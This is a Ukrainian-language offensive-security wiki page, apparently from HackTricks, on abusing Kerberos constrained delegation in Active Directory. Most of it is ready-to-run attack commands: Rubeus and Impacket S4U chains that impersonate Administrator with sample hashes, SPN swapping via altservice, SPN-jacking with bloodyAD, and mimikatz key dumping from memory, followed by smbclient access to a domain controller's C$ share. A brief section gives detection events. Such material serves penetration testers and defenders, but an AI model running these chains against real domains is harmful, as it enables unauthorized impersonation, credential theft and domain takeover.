# <span class="translation-source-anchor" id="constrained-delegation"></span>Обмежене делегування

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>Обмежене делегування

Використовуючи це, адміністратор домену може **дозволити** комп’ютеру **видати себе за користувача або комп’ютер** для будь-якої **служби** на машині.

- **Служба для користувача до себе (_S4U2self_):** Будь-який **обліковий запис служби, якому належить SPN** , зазвичай може отримати TGS до себе від імені довільного користувача. Якщо обліковий запис також має [TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) (T2A4D) у _userAccountControl_, цей TGS є **переспрямовуваним**, що й робить перехід протоколу безпосередньо корисним для **класичного обмеженого делегування**.
- **Служба для користувача через проксі (_S4U2proxy_):** **Обліковий запис служби** може отримати TGS від імені користувача для SPN, перелічених у **msDS-AllowedToDelegateTo**. Квиток-доказ, який використовується в S4U2Proxy, має бути **переспрямовуваним** квитком до служби, якій делегують: або справжнім квитком клієнта до служби, перехопленим у жертви, або квитком, створеним за допомогою **S4U2Self + T2A4D**.

**Примітка**: Якщо в AD користувача позначено як «_Обліковий запис конфіденційний і не може бути делегований_» або він є членом групи **Protected Users**, зазвичай ви **не зможете видавати себе за нього** через обмежене делегування. У сучасних доменах для облікових записів із дозволеним делегуванням віддавайте перевагу матеріалу **AES** , а не припущенням, що використовується лише RC4.

Це означає, що якщо ви **скомпрометуєте хеш служби** , то зможете **видавати себе за користувачів** і отримувати від їхнього імені **доступ** до будь-якої **служби** на зазначених машинах (можливе **підвищення привілеїв**).

Крім того, ви **матимете доступ не лише до служби, за яку користувач може видати себе, а й до будь-якої служби** , оскільки SPN (запитувана назва служби) не перевіряється (у квитку ця частина не зашифрована й не підписана). Тому, якщо ви маєте доступ до **служби CIFS** , то, наприклад, за допомогою прапорця `/altservice` у Rubeus зможете також отримати доступ до **служби HOST** . Ту саму вразливість підміни SPN використовують **Impacket getST -altservice** та інші інструменти.

Крім того, для експлуатації **DCSync** потрібен **доступ до служби LDAP на контролері домену**.

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**Примітка для оператора:** не покладайтеся лише на знімки екрана **ADUC** або BloodHound під час перевірки **gMSA/sMSA** . У цих облікових записів часто прихована звична вкладка Delegation, тому безпосередньо перелічуйте сирі атрибути **`userAccountControl`** і **`msDS-AllowedToDelegateTo`** .

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>Перехід протоколу чи обмежене делегування лише через Kerberos

Якщо скомпрометований обліковий запис має **T2A4D**, зазвичай можна пройти весь ланцюжок **`S4U2Self -> S4U2Proxy`** , маючи лише ключ служби/TGT.<sup>[[2]](#references)</sup>

Якщо він має лише **`msDS-AllowedToDelegateTo`** (класичний режим **«Use Kerberos only»** ), делегування все одно може бути вразливим, але квиток-доказ для S4U2Proxy має бути **переспрямовуваним квитком користувача до служби** , призначеним для служби, якій делегують. Один зі способів — перехопити TGS жертви з **LSASS/ccache** і передати його на другому етапі (`/tgs:` у Rubeus). **Непереспрямовуваного** квитка S4U2Self **недостатньо** для класичного обмеженого делегування; якщо це ваш єдиний квиток-доказ, натомість перевірте [делегування з обмеженням на основі ресурсів](resource-based-constrained-delegation.md).<sup>[[2]](#references)</sup>

Інший умовний шлях — спершу виконати перехід [RBCD](resource-based-constrained-delegation.md) до служби, якій делегують: якщо в результаті отримано **переспрямовуваний** квиток для потрібного користувача й служби, його можна перевірити як квиток-доказ для наступного переходу S4U2Proxy лише через Kerberos. Перевірте прапорці першого квитка, SPN служби, якій делегують, її список дозволених цілей і будь-які обмеження делегування для користувача; сам по собі контроль атрибута RBCD не гарантує можливості виконати другий перехід.

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>Примітки щодо обмеженого делегування між доменами (2025+)

Починаючи з **Windows Server 2012/2012 R2** , KDC підтримує **обмежене делегування між доменами/лісами** за допомогою розширень S4U2Proxy. У сучасних версіях (Windows Server 2016–2025) ця поведінка зберігається, а для позначення переходу протоколу додаються два SID у PAC:<sup>[[1]](#references)</sup>

- `S-1-18-1` (**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**), коли користувач пройшов звичайну автентифікацію.
- `S-1-18-2` (**SERVICE_ASSERTED_IDENTITY**), коли служба підтвердила особу користувача за допомогою переходу протоколу.

Якщо перехід протоколу використовується між доменами, очікуйте побачити в PAC `SERVICE_ASSERTED_IDENTITY` — це підтверджує успішне виконання кроку S4U2Proxy.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Інструменти Impacket / Linux (altservice і повний S4U)

У свіжих версіях Impacket (0.11.x+) доступні той самий ланцюжок S4U та заміна SPN, що й у Rubeus:<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

Якщо ви віддаєте перевагу спершу підробити ST користувача (наприклад, маючи лише офлайн-хеш), використовуйте **ticketer.py** разом із **getST.py** для S4U2Proxy. `tgssub.py` також стане в пригоді, якщо у вас уже є робочий ccache і потрібно лише замінити клас служби для того самого хоста. Див. відкриту проблему Impacket #1713 щодо актуальних нюансів (KRB_AP_ERR_MODIFIED, коли підроблений ST не відповідає ключу SPN).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>SPN-jacking: перенаправлення цілі обмеженого делегування

Класичне обмежене делегування дозволяє **рядок SPN** у `msDS-AllowedToDelegateTo`, а не незмінний SID цілі. Під час S4U2Proxy KDC визначає обліковий запис, якому наразі належить цей SPN, і шифрує квиток служби довгостроковим ключем цього облікового запису. Отже, контроль над обліковим записом делегування разом із правом `WriteSPN` для іншого облікового запису служби/комп’ютера дає змогу перенаправити незмінне обмеження делегування без `SeEnableDelegationPrivilege`.<sup>[[5]](#references)[[6]](#references)</sup>

Є два варіанти:<sup>[[5]](#references)</sup>

- **Ghost SPN-jacking:** дозволений SPN не має власника, оскільки його колишній власник був видалений, перейменований або втратив цей SPN. Додайте його безпосередньо до потрібного цільового облікового запису.
- **Live SPN-jacking:** SPN досі належить вихідному обліковому запису. Перевірка на дублікати SPN зазвичай блокує його призначення цільовому обліковому запису, тому потрібен `WriteSPN` для обох об’єктів: видаліть SPN у вихідного облікового запису, додайте його цільовому, отримайте квиток і відновіть початкову реєстрацію.

Наведена нижче узагальнена процедура для Linux переміщує дозволений SPN, запускає S4U від імені скомпрометованого суб’єкта делегування та змінює ім’я служби в квитку на потрібну службу на новій цілі.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

`-altservice` — це другий, окремий примітив. Квиток S4U2Proxy зашифровано для облікового запису, якому тепер належить `$DELEGATED_SPN`; оскільки ім’я служби квитка (`sname`) міститься поза зашифрованим тілом квитка, інструменти можуть підставити інший клас служби/ім’я хоста, якщо служба використовує той самий ключ облікового запису. SPN-jacking спершу змінює **ключ якого облікового запису** захищає квиток, тоді як підміна класу служби змінює **де цей квиток буде пред’явлено**.<sup>[[5]](#references)[[6]](#references)</sup>

У разі live jacking одразу після отримання квитка виконайте дві LDAP-зміни у зворотному порядку, щоб не порушити роботу легітимної служби. На контролерах домену з увімкненим аудитом облікових записів комп’ютерів шукайте подію безпеки **4742** , у якій `servicePrincipalName` видаляється з одного комп’ютера й невдовзі додається до іншого, особливо якщо ім’я хоста SPN відрізняється від `dNSHostName` цільового об’єкта. Співвіднесіть це з подією **4769**: у S4U2Self той самий обліковий запис указано як клієнта й службу, а S4U2Proxy заповнює поле **Transited Services**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>Налаштування делегування для контрольованого облікового запису

Для цього способу потрібні **ефективні права на запис** до атрибутів делегування облікового запису комп’ютера або служби (наприклад, `GenericAll` або `WriteDACL` з подальшою зміною ACL) **і** право користувача `SeEnableDelegationPrivilege` для облікового запису, який вносить зміни через LDAP. Microsoft вимагає ці повноваження під час зміни `msDS-AllowedToDelegateTo`; самих прав на керування об’єктом недостатньо, щоб обійти цю вимогу. Перш ніж використовувати LDAP-клієнт, як-от **bloodyAD** , щоб налаштувати делегування з переходом протоколу делегування.<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

Наявний обліковий запис комп’ютера може бути відповідним кандидатом, навіть якщо значення `ms-DS-MachineAccountQuota` дорівнює нулю: ця квота обмежує стандартний спосіб створення нових комп’ютерів, але не права на наявний об’єкт. Щоб скористатися налаштованим делегуванням, також потрібен контроль над ключем або паролем облікового запису, що делегує, коректне ім’я учасника-служби та цільовий користувач, облікові дані якого можна делегувати. Ці умови та фактичний рівень доступу до каталогу потрібно перевіряти окремо.

- Крок 1: **Отримайте TGT дозволеної служби**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> Існують **інші способи отримати квиток TGT** або **RC4** чи **AES256** , не маючи прав SYSTEM на комп’ютері, наприклад Printer Bug і необмежене делегування, ретрансляція NTLM та зловживання службою сертифікатів Active Directory.
>
> **Маючи лише цей квиток TGT (або його хеш), можна виконати цю атаку, не компрометуючи весь комп’ютер.**

- Крок 2: **Отримайте TGS для служби, видаючи себе за користувача**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**Докладніше на ired.team.**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation) і [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Огляд обмеженого делегування Kerberos (Microsoft Learn, 2025)](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [Зловживання делегуванням за допомогою Impacket (частина 2): обмежене делегування (Black Hills, 2025)](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Обмежене делегування Kerberos (ired.team)](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Kerberosity знищила домен: огляд наступальних методів Kerberos (SpecterOps)](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir — SPN-jacking: граничний випадок зловживання WriteSPN](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf — HTB Pirate](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
